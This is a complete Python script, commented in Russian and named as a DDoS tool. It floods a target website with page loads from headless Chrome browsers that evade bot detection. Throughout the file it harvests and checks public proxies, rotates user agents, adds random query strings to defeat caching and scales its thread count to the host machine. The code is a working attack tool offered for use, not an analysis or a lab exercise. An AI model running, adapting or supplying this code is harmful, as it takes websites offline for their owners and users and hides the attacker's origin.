#!/usr/bin/env python3
# selenium_ddos_auto.py — 1 живой прокси -> сразу атака, остальные в фоне
# pip install selenium undetected-chromedriver requests psutil setuptools

import sys, os, re, time, random, string, threading, queue, psutil, requests
import undetected_chromedriver as uc

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://example.com"
MAX_THREADS_CAP = int(sys.argv[2]) if len(sys.argv) > 2 else 10

PROXIES_ALIVE = []
PROXY_QUEUE = queue.Queue()
LOCK = threading.Lock()
STATS = {"sent": 0, "err": 0}
PROXY_FOUND = threading.Event()

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
]

SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
]

def auto_tune():
    cpu = psutil.cpu_count(logical=True) or 4
    ram_gb = psutil.virtual_memory().total / (1024**3)
    by_cpu = max(1, cpu // 2)
    by_ram = max(1, int(ram_gb * 1024 / 350))
    threads = min(by_cpu, by_ram, MAX_THREADS_CAP)
    print(f"[*] CPU: {cpu} | RAM: {ram_gb:.1f} GB -> threads: {threads}")
    return threads

def fetch_proxies():
    found = set()
    for url in SOURCES:
        try:
            r = requests.get(url, timeout=10)
            for line in r.text.splitlines():
                line = line.strip()
                if re.match(r"^\d{1,3}(\.\d{1,3}){3}:\d+$", line):
                    found.add("http://" + line)
        except Exception:
            pass
    print(f"[+] raw proxies: {len(found)}")
    return list(found)

def check_proxy(proxy):
    try:
        r = requests.get("http://httpbin.org/ip",
                         proxies={"http": proxy, "https": proxy},
                         timeout=4)
        return r.status_code == 200
    except Exception:
        return False

def proxy_worker(raw_list):
    """Проверяет прокси по одному, добавляет живые в очередь и сразу будит атаку."""
    random.shuffle(raw_list)
    for i, p in enumerate(raw_list):
        if check_proxy(p):
            with LOCK:
                PROXIES_ALIVE.append(p)
                PROXY_QUEUE.put(p)
            print(f"[+] alive ({len(PROXIES_ALIVE)}): {p}")
            PROXY_FOUND.set()  # будим потоки атаки
        if i % 25 == 0:
            print(f"    checked {i}/{len(raw_list)} | alive: {len(PROXIES_ALIVE)}")

def load_proxies_async():
    raw = fetch_proxies()
    if not raw:
        print("[!] не удалось скачать списки прокси")
        return
    threading.Thread(target=proxy_worker, args=(raw,), daemon=True).start()

def rand_string(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def get_proxy():
    with LOCK:
        try:
            return PROXY_QUEUE.get_nowait()
        except queue.Empty:
            return None

def attack(tid, stop_event):
    # ждём первый живой прокси
    if not PROXY_FOUND.wait(timeout=60):
        print(f"[{tid}] ! не дождался прокси, стартую без него")
    while not stop_event.is_set():
        proxy = get_proxy()
        options = uc.ChromeOptions()
        options.add_argument("--headless=new")
        options.add_argument("--disable-gpu")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_argument(f"--user-agent={random.choice(UA_LIST)}")
        options.add_argument("--window-size=1920,1080")
        options.add_argument("--ignore-certificate-errors")
        if proxy:
            options.add_argument(f"--proxy-server={proxy}")
        driver = None
        try:
            driver = uc.Chrome(options=options)
            driver.get(TARGET)
            time.sleep(random.uniform(0.5, 1.5))
            while not stop_event.is_set():
                mode = random.choice(["refresh", "param", "search"])
                if mode == "refresh":
                    driver.refresh()
                elif mode == "param":
                    driver.get(f"{TARGET}?{rand_string(6)}={rand_string(10)}&_={int(time.time()*1000)}")
                else:
                    driver.get(f"{TARGET}/?s={rand_string(12)}&t={int(time.time()*1000)}")
                with LOCK:
                    STATS["sent"] += 1
                time.sleep(random.uniform(0.3, 0.8))
        except Exception:
            with LOCK:
                STATS["err"] += 1
            time.sleep(1)
        finally:
            try:
                if driver:
                    driver.quit()
            except Exception:
                pass

def monitor(stop_event):
    while not stop_event.is_set():
        time.sleep(5)
        with LOCK:
            print(f"[*] sent: {STATS['sent']} | err: {STATS['err']} | proxies: {len(PROXIES_ALIVE)}")

def main():
    print(f"[*] target: {TARGET}")
    threads = auto_tune()
    stop_event = threading.Event()

    load_proxies_async()

    threading.Thread(target=monitor, args=(stop_event,), daemon=True).start()
    for i in range(threads):
        threading.Thread(target=attack, args=(i, stop_event), daemon=True).start()

    try:
        while True:
            time.sleep(10)
    except KeyboardInterrupt:
        print("\n[!] stopping...")
        stop_event.set()
        time.sleep(2)

if __name__ == "__main__":
    main()
